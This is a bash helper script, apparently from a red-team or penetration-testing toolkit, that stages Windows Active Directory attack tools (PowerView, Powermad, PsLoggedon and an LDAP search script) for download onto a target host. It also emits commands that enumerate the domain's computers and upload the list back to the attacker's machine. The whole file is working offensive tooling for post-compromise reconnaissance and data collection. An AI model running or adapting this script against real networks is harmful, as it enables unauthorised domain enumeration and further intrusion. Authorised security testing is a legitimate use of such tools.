#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
source "$SCRIPTDIR/general.sh"
source "$SCRIPTDIR/.env"

download_powerview() {
    if [[ -f "powerview.ps1" ]]; then
        echo "Powerview script already exists, skipping download."
        return 0
    fi
    cp /usr/share/windows-resources/powersploit/Recon/PowerView.ps1 PowerView.ps1
    generate_windows_download PowerView.ps1
    echo '. .\PowerView.ps1;'
}

download_powermad() {
    if [[ -d "Powermad" ]]; then
        echo "Powermad script already exists, skipping download."
    else
        local url="https://github.com/Kevin-Robertson/Powermad/archive/refs/heads/master.zip"
        wget "$url" -O powermad.zip >> "$trail_log"
        unzip -o powermad.zip >> "$trail_log"
        mv Powermad-master Powermad
    fi
    generate_windows_download Powermad/Powermad.ps1 Powermad.ps1
    echo '. .\Powermad.ps1;'

}
get_powerview_computers_command() {
    echo '. .\PowerView.ps1;'
    echo 'Get-DomainComputer | select -ExpandProperty name > computers.txt;'
    upload_file 'computers.txt'
}

download_ldap_search() {
    if [[ ! -f "ldap_search.ps1" ]]; then
        cp "$SCRIPTDIR/../ps1/ldap_search.ps1" ldap_search.ps1   
    fi
    generate_windows_download ldap_search.ps1
    echo '. .\ldap_search.ps1;'
}

download_psloggedon() {

    if [[ ! -f "/tmp/PsTools.zip" ]]; then
        wget "https://download.sysinternals.com/files/PSTools.zip" -O /tmp/PSTools.zip >> "$trail_log"
    fi
    if [[ ! -f "/tmp/PsLoggedon.exe" ]]; then
        pushd /tmp > /dev/null || exit
        unzip -u PSTools.zip >> "$trail_log"
        popd > /dev/null || exit
    fi
    if [[ ! -f "PsLoggedon.exe" ]]; then
        cp /tmp/PsLoggedon.exe .        
    fi
    generate_windows_download PsLoggedon.exe
    echo '.\PsLoggedon.exe;'
}